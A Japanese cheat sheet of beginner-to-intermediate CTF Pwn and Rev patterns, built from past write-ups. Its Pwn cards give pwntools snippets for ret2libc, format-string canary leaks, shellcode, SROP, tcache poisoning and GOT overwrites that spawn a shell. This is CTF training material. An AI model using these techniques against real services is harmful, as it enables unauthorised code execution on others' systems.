# 国内外 CTF の Pwn / Rev 初級〜中級の型（2020〜2026 の writeup より）

対象: 2026-11-29 の初級〜中級の学生向け Jeopardy。既存カード（existing-titles.txt）にある型は書かず、重要な補足は題名に「補足」と付けた。

既存カードと重複するため書かなかった型: ret2win の基本、seccomp ORW の基本、leave;ret のピボットの基本、ヒープ上の関数ポインタの上書き、printf(buf) での GOT 書き換えの基本、整数オーバーフローの基本、命令制限付きのシェルコード、隣の変数の上書きの基本、1 文字ずつの比較、main より前に動くコード。

調査上の注意: 調査の途中で WebSearch の上限に達したため、出典の一部は、構成を WebFetch で確かめた公式リポジトリのディレクトリ URL にした（README や solver があるのは確認済み）。

## 共通の前提（QEMU 上の x86_64 Linux コンテナ）

- ptrace が使えないことがある。gdb をアタッチしたり `gdb.debug()` を使ったり、ltrace/strace を使ったりできないことがあるので、`qemu-x86_64 -g 1234 ./chall` で起動し、別の端末で `gdb-multiarch -ex 'target remote :1234'` を使う。pwntools では `process(['qemu-x86_64','-g','1234','./chall'])` で起動し、gdb を手動でつなぐ。
- qemu-user ではメモリの配置が実機と違う（スタックの位置、PIE の基準が 0x5500... ではなく 0x4000... 前後になる、ASLR を無効にできない／ずれる）。手元の qemu で求めたアドレスは使わず、**オフセットだけを使い、絶対アドレスは必ず remote でリークする**。
- `qemu-x86_64 -strace ./chall` を ltrace/strace の代わりに使える（syscall だけを表示し、libc の関数呼び出しは出ない）。
- 配られた libc を使うには、`pwninit` または `patchelf --set-interpreter ./ld-linux-x86-64.so.2 --set-rpath . ./chall` を使うか、`qemu-x86_64 -L <rootfs>` を使う。Dockerfile があれば、同じイメージから libc を取り出すのが確実。

## checksec から型を選ぶ早見表

| checksec の結果 | まず試す型 |
|---|---|
| NX 無効 / RWX セグメントあり | シェルコード |
| Canary なし・PIE なし・win がある | ret2win（+ movaps 用の ret） |
| Canary なし・PIE なし・win がない | puts で GOT をリーク → ret2libc、静的リンクなら ROP で execve |
| Canary あり | FSB でリーク / scanf でスキップ / fork でブルートフォース / 戻りアドレス以外を狙う |
| PIE あり | %p でコードアドレスをリーク / 部分上書き / 問題文が出すアドレスを使う |
| Partial RELRO | GOT の上書きが有効 |
| Full RELRO | 戻りアドレス（environ でスタックをリーク）、古い glibc なら __free_hook |
| seccomp（`seccomp-tools dump`） | ORW。open が禁止なら openat |

---

## Pwn

### [Pwn] 補足: ret2win / system 呼び出しで落ちる → movaps のスタックアライメント
- 見分け方: x86_64 で win や system に飛んだのに `movaps xmmword ptr [rsp+...]` で SIGSEGV になる。ローカルでは動くのに remote で落ちる、という報告も多い。
- 解法: 関数に入る時点で rsp が 16 の倍数 + 8 になっている必要がある。ROP チェーンの先頭に `ret` を 1 つ足して 8 バイトずらす。または win の `push rbp` の次の命令に飛ぶ。
- コードの要点:
  ```python
  ret = ROP(elf).find_gadget(['ret'])[0]
  payload = b'A'*off + p64(ret) + p64(elf.sym.win)
  ```
- 落とし穴: ret を足すと逆にずれることがある（チェーンの長さによる）。両方試す。32bit では起きない。
- 出典: UIUCTF 2023 Chainmail https://infosecwriteups.com/uiuctf-2023-chainmail-a4b2de56a680 / ImaginaryCTF 2023 ret2win https://github.com/ImaginaryCTF/ImaginaryCTF-2023-Challenges

### [Pwn] 補足: 隣の変数の上書き → エンディアン・比較の仕方・入力関数
- 見分け方: `if (x == 0xdeadbeef)` のような判定。または `strcmp(pass, "...")` の後で gets を使っている。
- 解法: 値はリトルエンディアンで並べる（`p32(0xdeadbeef)` は `ef be ad de` になる）。strcmp だけで判定しているなら、`"正しい文字列\0" + パディング` で比較を通しつつ、その後ろを上書きできる。
- コードの要点: `p32(v)` / `p64(v)` を使う。`flat({off: p32(0xcafebabe)})` を使うとオフセットを間違えにくい。
- 落とし穴: int か long かで幅が変わる。変数の並びはソースの宣言順と一致しないので逆アセンブル（`[rbp-0x..]`）で確かめる。fgets だと末尾の `\n` も書き込まれる。
- 出典: LA CTF 2023 gatekeep / bot https://github.com/uclaacm/lactf-archive/tree/main/2023/pwn / picoCTF 2022 buffer overflow 2（32bit、引数をスタックに置く） https://y4riss.github.io/posts/picoctf-bufferoverflow2

### [Pwn] 書式文字列でカナリアをリークしてから BOF
- 見分け方: checksec に `Canary found` があり、printf(buf) と、後で read/gets/scanf("%s") の両方がある。
- 解法: `%N$p` を総当たりして、末尾が `00` の 8 バイト値（カナリア）を見つける。次の BOF では「パディング + カナリア + saved rbp + 戻りアドレス」を送る。同じ printf で PIE や libc のアドレスも一緒にリークしておく。
- コードの要点:
  ```python
  io.sendline(b'%9$p.%15$p'); canary, leak = [int(x,16) for x in io.recvline().split(b'.')]
  payload = b'A'*off_to_canary + p64(canary) + b'B'*8 + p64(target)
  ```
- 落とし穴: `scanf("%s")` は空白類（0x09〜0x0d、0x20）を含むカナリアを入力できず、そのときは失敗する（再試行する）。カナリアは fork でなければ接続ごとに変わる。
- 出典: WaniCTF 2023 Canaleak https://github.com/wani-hackase/wanictf2023-writeup/tree/main/pwn/Canaleak / BCACTF 4.0 (2023) ROP 'til you drop https://ctftime.org/writeup/37246

### [Pwn] scanf の書式で書き込みを飛ばしてカナリアを守る
- 見分け方: `scanf("%d")` や `scanf("%lf")` で配列の要素を順に読み、上限を超えてカナリアや戻りアドレスに届く。
- 解法: 数値として読めない `+`、`-`、`.` だけを送ると、scanf は失敗してその場所を書き換えない（入力が残る場合は数値の書式次第）。カナリアの位置ではこれを送って値を残し、その次で戻りアドレスに win を書く。
- コードの要点: double の場合は `struct.unpack('<d', p64(addr))[0]` を `repr` にして送る。int の場合は `str(u32(...))` を送る。
- 落とし穴: `%d` に `-` を送ると、実装によっては入力がバッファに残ってループが壊れる。`%lf` に送る値は丸めで変わらないよう repr で送る。
- 出典: WaniCTF 2024 do_not_rewrite https://github.com/wani-hackase/wanictf2024-writeup/tree/main/pwn/do_not_rewrite

### [Pwn] PIE のベースのリーク（%p・表示されるアドレス・部分上書き）
- 見分け方: checksec に `PIE enabled` がある。win がある。
- 解法: (1) FSB で、スタック上の戻りアドレス（下位 3 桁が main+xx と一致する値）をリークして、`elf.address = leak - off` を求める。(2) 問題文がヒントとして main などのアドレスを表示するならそれを使う。(3) リークできないなら戻りアドレスの下位 1〜2 バイトだけを書き換える（ページ内の下位 12 ビットは固定、2 バイトなら 1/16 の当たりを繰り返す）。
- コードの要点:
  ```python
  elf.address = leak - elf.sym.main - 0x2a   # 下位 3 桁が 000 になるか確認
  payload = b'A'*off + p16((elf.sym.win & 0xffff))   # 部分上書き
  ```
- 落とし穴: read で書けば改行は付かないが、gets/fgets では末尾に NUL や `\n` が付き、3 バイト目が壊れる。qemu-user ではベースが実機と違うので、手元で求めた絶対アドレスは使わない。
- 出典: BCACTF 4.0 (2023) https://ctftime.org/writeup/37246 / WaniCTF 2024 do_not_rewrite（ヒントの関数アドレスを使う） https://github.com/wani-hackase/wanictf2024-writeup/tree/main/pwn/do_not_rewrite

### [Pwn] ret2libc（puts で GOT をリーク → main に戻る → system("/bin/sh")）
- 見分け方: Canary がなく、PIE もなく、win もない。BOF がある。libc.so.6 が配られている。
- 解法: 1 段目で `pop rdi; puts@got; puts@plt; main` を実行し、libc のアドレスをリークする。libc.address を求め、2 段目で `ret; pop rdi; "/bin/sh"; system` を実行する。
- コードの要点:
  ```python
  rop = ROP(elf); rop.puts(elf.got.puts); rop.main()
  io.sendline(b'A'*off + rop.chain()); leak = u64(io.recvline()[:-1].ljust(8,b'\0'))
  libc.address = leak - libc.sym.puts
  rop2 = ROP(libc); rop2.raw(rop2.ret); rop2.system(next(libc.search(b'/bin/sh\0')))
  ```
- 落とし穴: gcc 2.34 以降でビルドしたバイナリには `pop rdi; ret` がないことが多い（__libc_csu_init がなくなった）。その場合は printf/puts の後で rdi に残っている値を使うか、libc 側のガジェットを使う。リークの下位 3 桁が libc の offset と一致するかで、libc が合っているか確かめる。
- 出典: WaniCTF 2023 ret2libc https://github.com/wani-hackase/wanictf2023-writeup/tree/main/pwn/ret2libc / n00bzCTF 2023 https://ctftime.org/writeup/37244 / ctf-wiki 基本 ROP https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/basic-rop/

### [Pwn] libc が配られない → リークした下位 3 桁で libc を特定
- 見分け方: バイナリだけが配られている。Dockerfile の `FROM ubuntu:22.04` などで推測できる。
- 解法: puts と printf など 2 つ以上の関数のアドレスをリークし、libc.rip / libc-database で検索して libc を絞る。Dockerfile があればそのイメージから `/lib/x86_64-linux-gnu/libc.so.6` を取り出すのが確実。
- コードの要点: `for f in ['puts','printf','read']: rop.puts(elf.got[f])` で一度に出力する。
- 落とし穴: 遅延バインディングなので、まだ呼ばれていない関数の GOT は PLT を指している。リークするのは呼ばれた後の関数にする。
- 出典: n00bzCTF 2023（puts と setvbuf の 2 つをリーク） https://ctftime.org/writeup/37244 / pwntools ELF ドキュメント https://docs.pwntools.com/en/stable/elf/elf.html（個別の writeup は検索の上限のため追加で確かめられなかった）

### [Pwn] one_gadget で 1 アドレスだけ書けばシェル
- 見分け方: libc のベースは分かったが、書けるのが 8 バイト 1 つだけ（GOT 1 つ、__malloc_hook、戻りアドレス 1 つ）。
- 解法: `one_gadget libc.so.6` で候補を出し、制約（`rsp+0x40 == NULL`、`r12 == NULL` など）を満たす候補を順に試す。BOF なら後ろに `p64(0)` を並べたり、`pop r12` で制約を作る。
- コードの要点: `for og in [0xebcf1, 0xebcf5, 0xebcf8]: try: ...`（値は libc ごとに違う）
- 落とし穴: glibc 2.34 以降は制約が厳しく、1 つも当たらないことがある。その場合は system("/bin/sh") の ROP に戻る。制約は呼び出し時点のレジスタ状態に依存するので、qemu の gdb stub で確かめる。
- 出典: HTB Cyber Apocalypse 2023 Void（pop r12-r15 で制約を満たす） https://jesuscries.gitbook.io/home/ctf-writeups/binary-exploitation/htb-cyber-apocalypse-2023-void / https://ctftime.org/writeup/16205（FSB でリーク + one_gadget）

### [Pwn] ROP で execve（ret2syscall・静的リンク）
- 見分け方: `statically linked` で、libc が中に入っている。または `pop rax; ret`、`syscall` のガジェットが用意されている（初級向けの問題）。
- 解法: rax=59、rdi="/bin/sh" のアドレス、rsi=0、rdx=0 にして syscall する。"/bin/sh" がなければ、`read` で .bss に書き込んでから使う。
- コードの要点:
  ```python
  rop = ROP(elf); rop.execve(next(elf.search(b'/bin/sh\0')), 0, 0)   # 静的リンクならこれで組める
  # 手で組む場合: rop.raw([pop_rax,59,pop_rdi,binsh,pop_rsi,0,pop_rdx,0,syscall])
  ```
- 落とし穴: `pop rdx; pop rbx; ret` のように余計な pop が付くガジェットが多い。32bit は eax=11、`int 0x80` で、引数は ebx/ecx/edx。ROPgadget は `--binary chall --only "pop|ret"` で探す。
- 出典: WaniCTF 2023 beginners_rop https://github.com/wani-hackase/wanictf2023-writeup/tree/main/pwn/beginners_rop / SECCON Beginners CTF 2023 elementary_rop https://github.com/SECCON/SECCON_Beginners_CTF_2023/tree/main/pwnable/elementary_rop / pwntools ROP https://docs.pwntools.com/en/stable/rop/rop.html

### [Pwn] NX が無効 → スタックやバッファにシェルコードを置く
- 見分け方: checksec に `NX disabled` または `Has RWX segments` がある。バッファのアドレスが表示される。mmap(PROT_EXEC) した領域に read する。
- 解法: shellcraft で execve のシェルコードを作り、戻りアドレスをバッファのアドレス（または `jmp rsp` ガジェット）にする。
- コードの要点:
  ```python
  context.arch = 'amd64'; sc = asm(shellcraft.sh())
  payload = sc.ljust(off, b'\x90') + p64(buf_addr)
  ```
- 落とし穴: `push` するとシェルコード自身を上書きすることがある（rsp がシェルコードのすぐ後ろにある場合）。先頭で `sub rsp, 0x100` する。strcpy 経由なら NUL を含めない。qemu-user ではスタックのアドレスが実機と違うので、表示されたアドレスを使う。
- 出典: WaniCTF 2023 shell_basic https://github.com/wani-hackase/wanictf2023-writeup/tree/main/pwn/shell_basic / ctf-wiki ret2shellcode https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/basic-rop/

### [Pwn] 補足: 整数の符号 → 負のインデックスで配列の外に書く
- 見分け方: `if (idx < 10) arr[idx] = v;` のように上限だけを確かめている。idx は int。
- 解法: 負の idx で、配列より前にある GOT（.bss の配列なら少し下に GOT がある）や、スタック上の戻りアドレスに書く。`(target - arr_base) / sizeof(elem)` で idx を求める。
- コードの要点: `idx = (elf.got.puts - elf.sym.arr) // 8; io.sendline(str(idx)); io.sendline(str(elf.sym.win))`
- 落とし穴: 要素が 4 バイトの int なら 8 バイトのアドレスを 2 回に分けて書く。%u で読んでいれば 2^32 から引いた値を送る。
- 出典: SECCON Beginners CTF 2023 poem（符号付きの範囲チェックの不備） https://qiita.com/BinomialSheep/items/6c767697ebaca3afec9c / https://github.com/SECCON/SECCON_Beginners_CTF_2023/tree/main/pwnable/poem

### [Pwn] off-by-one / NUL バイトのはみ出し
- 見分け方: `for (i=0; i<=size; i++)`、`buf[read(...)] = 0`、`strncat`、サイズちょうどの `strcpy`。1 バイトだけはみ出す。
- 解法: スタックでは、saved rbp の最下位バイトを 0 にすると、呼び出し元の `leave; ret` で rsp が下にずれ、バッファ内の偽の戻りアドレスに飛ぶ（バッファ全体に ret スレッド + 目的のアドレスを並べる）。ヒープでは、次のチャンクの size を 1 バイト書き換えてチャンクを重ねる（中級）。
- コードの要点: `payload = (p64(ret)*((size-8)//8) + p64(win)).ljust(size, b'\0')`
- 落とし穴: ずれ方はスタックのアドレスで変わるので、何度か試す。qemu-user と実機ではスタックの下位バイトが違うので、手元で当たっても remote では確率が変わる。
- 出典: ctf-wiki off-by-one https://ctf-wiki.org/pwn/linux/user-mode/heap/ptmalloc2/off-by-one/

### [Pwn] 任意アドレス書き込みで GOT を上書き（「アドレスと値を入力」型）
- 見分け方: `*(long*)addr = val;` を 1 回させてくれる。Partial RELRO で PIE なし。
- 解法: 書いた後に呼ばれる関数（exit、puts、printf、__stack_chk_fail）の GOT を win または system にする。引数に自分の文字列が入る関数（`puts(buf)`、`atoi(buf)` など）の GOT を system にして "/bin/sh" を入力するのも定番。
- コードの要点: `io.sendline(hex(elf.got.exit)); io.sendline(hex(elf.sym.win))`
- 落とし穴: Full RELRO の GOT は読み取り専用。__stack_chk_fail の GOT を書き換えると、カナリアを壊すことが win の呼び出しに変わる。
- 出典: LA CTF 2023 rickroll（glibc 2.31 同梱、FSB で GOT を書く） https://github.com/uclaacm/lactf-archive/tree/main/2023/pwn/rickroll / redpwnCTF 2020（__stack_chk_fail の GOT） https://ctftime.org/writeup/22136

### [Pwn] 補足: 書式文字列が 1 回だけ → GOT を main に戻してループにする
- 見分け方: printf(buf) の後すぐに exit、puts、または return があり、1 回ではリークと書き込みを両方できない。
- 解法: 1 回目で「exit@got（または後で呼ばれる関数の GOT）を main に書く + libc をリークする」を同時にする。2 回目以降で printf@got を system にし、"/bin/sh" を送る。
- コードの要点:
  ```python
  p = fmtstr_payload(off, {elf.got.exit: elf.sym.main}, write_size='short')
  p2 = fmtstr_payload(off, {elf.got.printf: libc.sym.system})
  ```
- 落とし穴: offset は `AAAAAAAA.%1$p.%2$p...` で探すか、`FmtStr(exec_fmt)` で自動で求める。fmtstr_payload はアドレスを後ろに置くので NUL は問題にならないが、入力長の上限は確かめる。fgets の上限を超えると後半が切れる。
- 出典: picoCTF 2024 format string 3（puts の GOT を system に） https://tlkroll.github.io/write-ups/2024/12/22/got-overwrite.html / pwntools fmtstr https://docs.pwntools.com/en/stable/fmtstr.html

### [Pwn] Full RELRO → libc の environ からスタックのアドレスを得て戻りアドレスを書く
- 見分け方: checksec に `Full RELRO` があり、任意アドレスの読み書き（FSB や配列の範囲外アクセス）ができる。
- 解法: libc のベースをリークし、`libc.sym.environ` を読んでスタックのアドレスを得る。そこから main の戻りアドレスの位置（固定の差）を求め、ROP チェーンや one_gadget を書く。
- コードの要点: `stack = u64(read(libc.sym.environ)); ret_addr = stack - 0x120`（差は gdb stub で確かめる）
- 落とし穴: environ から戻りアドレスまでの差は、環境変数や引数の量で変わる。qemu と Docker の実機で違うので、ret の位置を周辺の値で確かめる（libc_start_main+xx の値を探す）。
- 出典: LA CTF 2023 rut-roh-relro https://github.com/uclaacm/lactf-archive/tree/main/2023/pwn/rut-roh-relro

### [Pwn] 補足: tcache の UAF で heap と libc をリークする
- 見分け方: free の後でポインタを NULL にしない（show/edit が free 済みのものにも使える）。メニュー形式の CRUD。
- 解法: 0x410 より大きいチャンク（tcache に入らない）を free して show すると、unsorted bin の fd に main_arena のアドレスが出るので libc を求める。tcache のチャンクを show すると heap のアドレスが出る（glibc 2.32 以降は `>>12` で XOR された値）。
- コードの要点:
  ```python
  add(0, 0x500); add(1, 0x20); free(0); libc.address = u64(show(0)[:8]) - (libc.sym.main_arena + 96)
  heap_key = u64(show(tcache_chunk)[:8])     # 最初に free したチャンクなら pos>>12 そのもの
  ```
- 落とし穴: top chunk と隣り合うと統合されて unsorted bin に入らないので、仕切りのチャンクを 1 つ確保しておく。main_arena は libc.sym にないことがあるので、`__malloc_hook + 0x10`（2.33 以前）や手で求めた値を使う。
- 出典: SECCON Beginners CTF 2023 No_Control（未初期化変数による UAF） https://github.com/SECCON/SECCON_Beginners_CTF_2023/tree/main/pwnable/No_Control / crewCTF 2024 Ulele https://n132.github.io/2024/08/07/Ulele.html

### [Pwn] tcache poisoning（free 済みチャンクの next を書き換えて任意の位置を malloc）
- 見分け方: UAF で free 済みのチャンクを edit できる、または double free ができる。glibc のバージョンが分かる。
- 解法: tcache の next を目的のアドレスにし、2 回 malloc して目的のアドレスを得る。目的は glibc 2.33 以前なら `__free_hook` を system にして `free("/bin/sh")`。2.34 以降ではフックがないので、GOT（Partial RELRO なら）、スタック（environ）、ヒープ上の関数ポインタを狙う。
- コードの要点:
  ```python
  free(a); free(b); edit(b, p64(target ^ (b_addr >> 12)))   # 2.32 以降の safe-linking
  add(x); add(y)  # y が target
  ```
- 落とし穴: 2.32 以降は目的のアドレスが 16 バイト境界でないと `malloc(): unaligned tcache chunk` で落ちる。tcache の count が 0 だと取り出されないので、先に 2 つ free しておく。2.29 以降の double free は key の検査があるので、key（bk）を書き換えるか fastbin を経由する。
- 出典: corCTF 2022 cshell2 https://ctftime.org/writeup/35951 / CSAW 2021 word_games（safe-linking の解説） https://github.com/comed-ian/word_games

### [Pwn] 補足: seccomp → 先に seccomp-tools で許可された syscall を読む
- 見分け方: `prctl`、`seccomp` のシンボルがある。シェルコードで execve すると `Bad system call` になる。
- 解法: `seccomp-tools dump ./chall` で許可一覧を見る。open がなければ openat、read がなければ pread64/readv、write がなければ sendfile。flag のパスが分からなければ getdents64 でディレクトリを読む。
- コードの要点: `sc = shellcraft.openat(-100, '/flag.txt', 0) + shellcraft.read('rax', 'rsp', 0x100) + shellcraft.write(1, 'rsp', 0x100)`
- 落とし穴: seccomp-tools は ptrace を使うので、QEMU の環境では動かないことがある。その場合は `seccomp-tools disasm` に BPF を抜き出して渡すか、逆アセンブルした filter の配列を読む。arch の検査（x32 の 0x40000000 を足した番号）が抜けていれば x32 の syscall 番号で回避できる。
- 出典: ImaginaryCTF 2023 mailman（seccomp + heap、中級） https://github.com/ImaginaryCTF/ImaginaryCTF-2023-Challenges

### [Pwn] 補足: スタックピボット → read で .bss に 2 段目を書いてから移る
- 見分け方: 戻りアドレスの後ろに 2〜3 個しか書けない（read のサイズが小さい）。
- 解法: 1 段目で `read(0, bss+0x800, 0x200)` を呼び、続けて `pop rbp; bss+0x800-8; leave; ret` で rsp を .bss に移す。2 段目で ret2libc や ORW をする。
- コードの要点: `rop.read(0, bss, 0x200); rop.migrate(bss)`（pwntools の `migrate` が leave;ret のピボットを組む）
- 落とし穴: .bss の先頭付近にピボットすると、system などの関数がスタックを大きく使って GOT や stdout を壊す。.bss + 0x800 以上にする。
- 出典: pwntools ROP.migrate https://docs.pwntools.com/en/stable/rop/rop.html

### [Pwn] SROP（syscall ガジェットしかない極小バイナリ）
- 見分け方: アセンブリで書いた小さいバイナリで、pop のガジェットがほとんどなく、`syscall; ret` と、read の戻り値で rax を決められる箇所がある。
- 解法: rax=15（rt_sigreturn）にして syscall し、スタックに置いた SigreturnFrame で全レジスタを設定して execve(binsh,0,0) する。rax=15 は、read で 15 バイト読ませて作る。
- コードの要点:
  ```python
  f = SigreturnFrame(); f.rax = 59; f.rdi = binsh; f.rsi = 0; f.rdx = 0; f.rip = syscall_ret
  payload = b'A'*off + p64(syscall_ret) + bytes(f)
  ```
- 落とし穴: "/bin/sh" の置き場所がなければ、1 回目の frame で read(0, bss, ...) と rsp=bss を設定して 2 回に分ける。context.arch を必ず設定する。
- 出典: ImaginaryCTF 2023 minimal https://github.com/ImaginaryCTF/ImaginaryCTF-2023-Challenges / ctf-wiki SROP https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/advanced-rop/srop/

### [Pwn] fork するサーバ → カナリアを 1 バイトずつ総当たり
- 見分け方: 接続ごとに fork するだけで、exec しない（カナリアとアドレスが毎回同じ）。落ちたかどうかが応答で分かる。
- 解法: カナリアの先頭バイト（0x00）の次から 1 バイトずつ 256 通り試し、落ちなかった値を確定する。同じ方法で saved rbp と戻りアドレスも求めて PIE を破る。
- コードの要点: `for b in range(256): r=remote(..); r.send(pad+known+bytes([b])); if b'stack smashing' not in r.recvall(timeout=1): known+=bytes([b])`
- 落とし穴: 応答の違い（"stack smashing" の有無、接続の切れ方）を先に確かめる。試行回数が多いので、remote の負荷とレート制限に注意する。xinetd 型（毎回 exec）では使えない。
- 出典: ctf-wiki canary https://ctf-wiki.org/pwn/linux/user-mode/mitigation/canary/

### [Pwn] ret2csu（rdx・rsi を設定するガジェットがない）
- 見分け方: 古い gcc でビルドされていて `__libc_csu_init` がある。`pop rdx` がない。
- 解法: csu の後半（pop rbx, rbp, r12, r13, r14, r15）と前半（mov rdx, r15 / mov rsi, r14 / mov edi, r13d / call [r12+rbx*8]）を組み合わせ、3 引数の関数呼び出しを作る。
- コードの要点: `rop.ret2csu(edi=0, rsi=bss, rdx=0x100, call=elf.got.read)`（pwntools にある）
- 落とし穴: glibc 2.34 以降でビルドしたバイナリには __libc_csu_init がない。その場合は libc のガジェットか、関数の戻り値・残ったレジスタを使う。call は関数のアドレスそのものではなく、関数ポインタが入っているアドレス（GOT）を指定する。
- 出典: https://ctftime.org/writeup/36083（ret2csu + canary + PIE） / ctf-wiki 中級 ROP https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/medium-rop/

### [Pwn] 入力関数ごとに送れないバイトを先に確かめる
- 見分け方: 何を入力するときも当てはまる（payload の途中で切れる、落ちる位置が変わる）。
- 解法: gets は `\n` で止まり、末尾に NUL を付ける。fgets はサイズ - 1 まで読み、`\n` も含む。scanf("%s") は空白類で止まる。strcpy は NUL で止まる。read はそのまま読む。アドレスに入る `0x0a`、`0x20`、`0x00` を避けるか、ガジェットを変える。
- コードの要点: `assert b'\n' not in payload` / read なら `io.send()` を使い、sendline は使わない。
- 落とし穴: read が 2 回続くとき、1 回目の sendline の改行が 2 回目の入力に混ざる。`sendafter(prompt, data)` でプロンプトを待つ。
- 出典: WaniCTF 2023 Canaleak（scanf と空白類のカナリア） https://github.com/wani-hackase/wanictf2023-writeup/tree/main/pwn/Canaleak

### [Pwn] 32bit の ret2win / ret2libc（引数はスタック）
- 見分け方: `ELF 32-bit`、`i386`。picoCTF や学生向けの大会で初級として出やすい。
- 解法: 関数の後ろに「偽の戻りアドレス、引数 1、引数 2」を並べる。pop rdi は要らない。ret2libc なら `puts@plt, main, puts@got` → `system, 0xdeadbeef, binsh`。
- コードの要点: `payload = b'A'*off + p32(elf.sym.win) + p32(0) + p32(0xcafef00d) + p32(0xf00df00d)`
- 落とし穴: context.arch='i386' にする。qemu-i386 が要る（qemu-x86_64 では動かない）。
- 出典: picoCTF 2022 buffer overflow 2 https://trees-daily-journal.gitbook.io/trees-daily-journal/ctf-writeups/picoctf/binary-exploitation/picoctf-2022/buffer-overflow-2

### [Pwn] 補足: QEMU の gdb stub でのオフセット確認と pwntools の運用
- 見分け方: 環境の前提（ptrace が使えない）。
- 解法: `cyclic(200)` を送り、gdb stub で落ちたときの rsp の値（`x/gx $rsp`）から `cyclic_find` でオフセットを求める。core ファイルが出る環境なら `Coredump` を使う。remote の前に `LOCAL`/`REMOTE` の引数で切り替える雛形を作っておく。
- コードの要点:
  ```python
  io = remote(H,P) if args.REMOTE else process(['qemu-x86_64','-g','1234','./chall']) if args.GDB else process('./chall')
  off = cyclic_find(p64(crash_rsp_value)[:4])   # 64bit は rip ではなく ret 直前の rsp の内容を使う
  ```
- 落とし穴: 64bit では非正規のアドレスで ret すると rip は書き換わらず、ret 命令で止まる。`info registers rip` ではなく `[rsp]` を読む。qemu-user の gdb stub は `vmmap` がうまく動かないことがあるので、`info proc mappings` が使えなければ `-d page` やリークした値から求める。
- 出典: pwntools cyclic https://docs.pwntools.com/en/stable/util/cyclic.html / pwntools gdb https://docs.pwntools.com/en/stable/gdb.html

---

## Rev

### [Rev] strings・ltrace だけで済む（比較文字列がそのまま入っている）
- 見分け方: 小さい ELF で、`strcmp`/`strncmp`/`memcmp` をインポートしている。
- 解法: `strings -n 6 chall | grep -i flag` を試し、次に `ltrace ./chall` で strcmp の引数を見る。flag が分割されていれば `strings -el`（UTF-16）や Ghidra の定義済み文字列を見る。
- コードの要点: ptrace が使えない環境では ltrace が動かないので、`LD_PRELOAD` で strcmp を差し替えて引数を表示する（`int strcmp(const char*a,const char*b){fprintf(stderr,"%s|%s\n",a,b);...}`）か、`qemu-x86_64 -g` で strcmp に breakpoint を置いて `x/s $rsi` を読む。
- 落とし穴: 静的リンクのバイナリでは LD_PRELOAD が効かない。スタック上で 1 文字ずつ組み立てる文字列（`mov byte [rbp-x], 0x66`）は strings に出ないので逆アセンブルを読む。
- 出典: WaniCTF 2023 Just_Passw0rd https://github.com/wani-hackase/wanictf2023-writeup/tree/main/rev/Just_Passw0rd / LA CTF 2024 shattered-memories https://github.com/uclaacm/lactf-archive/tree/main/2024/rev/shattered-memories

### [Rev] 可逆な変換（加算・回転・置換・XOR）を逆向きにたどる
- 見分け方: 入力に `(c + i) ^ k`、`rol`、`table[c]` などの変換をしてから定数配列と比べる。変換が 1 文字ずつで、他の文字に依存しない。
- 解法: Ghidra で定数配列（DAT_...）を抜き出し、変換を逆順・逆演算で書く（加算 ↔ 減算、rol ↔ ror、table ↔ 逆テーブル）。逆関数を作りにくければ、1 文字ずつ 256 通りを順方向に試す。
- コードの要点: `flag = bytes(((t ^ k) - i) & 0xff for i, t in enumerate(target))`
- 落とし穴: `& 0xff` を忘れる。char が符号付きで、算術シフトになる箇所がある。前の文字に依存する変換（CBC 風）は、後ろから解く。
- 出典: SECCON Beginners CTF 2023 reversing（half / three など） https://github.com/SECCON/SECCON_Beginners_CTF_2023/tree/main/reversing

### [Rev] XOR の鍵を求める（既知の flag 形式から）
- 見分け方: 定数配列と入力を XOR して比べる。鍵が 1 バイト、短い繰り返し、または `i` から作る値。
- 解法: flag の先頭（`flag{`、`ctf4b{`、`FLAG{` など）が分かっているので、`cipher[:n] ^ prefix` で鍵の候補を得て、周期を探す。鍵が rand(seed) から作られる場合は、同じ libc の rand を ctypes で再現する。
- コードの要点: `from ctypes import CDLL; libc = CDLL('libc.so.6'); libc.srand(seed); key = [libc.rand() & 0xff for _ in range(n)]`
- 落とし穴: srand(time(0)) なら、配られたファイルの時刻や出力された時刻の近くを総当たりする。Python の random と libc の rand は別物。
- 出典: 個別の writeup URL は検索の上限のため確かめられなかった。WaniCTF 2024 rev（gates / thread など） https://github.com/wani-hackase/wanictf2024-writeup/tree/main/rev を参照。既存の [Crypto] XOR カードも見る

### [Rev] Python バイトコード（.pyc）を読む
- 見分け方: `.pyc` ファイルが配られる、または `marshal.loads` されたコードが埋め込まれている。
- 解法: 先頭 4 バイトのマジックナンバーで Python のバージョンを特定し、3.8 以前なら uncompyle6/decompyle3、それ以降なら pycdc、または pylingual（3.11 以降にも対応）でデコンパイルする。デコンパイルに失敗したら、同じバージョンの Python で `dis.dis(marshal.loads(data[16:]))` を読む。
- コードの要点: `import marshal, dis; co = marshal.loads(open('a.pyc','rb').read()[16:]); dis.dis(co)`（3.7 以降はヘッダが 16 バイト）
- 落とし穴: marshal は同じバージョンの Python でしか読めない（uv や pyenv で揃える）。pycdc は 3.11 以降で一部の構文を出せないので、pycdas で逆アセンブルした結果と合わせる。
- 出典: https://ctftime.org/writeup/39513 / https://gist.github.com/t-wy/d89e8c430eba9d624168cdf1fa465e53（3.11 以降の pyc の扱い）

### [Rev] PyInstaller で固めた実行ファイル
- 見分け方: strings に `PyInstaller`、`_MEIPASS`、`pyiboot01_bootstrap` が出る。ファイルが数 MB ある。Windows の exe も多い。
- 解法: pyinstxtractor で展開し、`<名前>.pyc`（エントリポイント）を前のカードの手順でデコンパイルする。import している自作モジュールは `PYZ-00.pyz_extracted/` にある。
- コードの要点: `python3.11 pyinstxtractor.py chall.exe` → `pycdc chall.exe_extracted/main.pyc`
- 落とし穴: pyinstxtractor をビルドしたときと違うバージョンの Python で動かすと、PYZ の中身を展開しない。抽出時に表示されるバージョンに合わせる。暗号化された PYZ（古い PyInstaller の key）は、`pyimod00_crypto_key` から鍵を取る。
- 出典: https://infosecwriteups.com/demystifying-pyinstaller-a-journey-into-decompiling-python-executables-abb84ef5a7bb / pyinstxtractor FAQ https://github.com/extremecoders-re/pyinstxtractor/wiki/Frequently-Asked-Questions

### [Rev] Java（.jar / .class / APK）のデコンパイル
- 見分け方: `.jar`、`.class`（先頭が `CAFEBABE`）、`.apk`。
- 解法: jadx-gui、CFR、または Vineflower（Fernflower 系）でデコンパイルし、判定するメソッドを読む。ほとんどの場合、ソースがそのまま読める。判定のロジックだけを Python に写して逆算する。
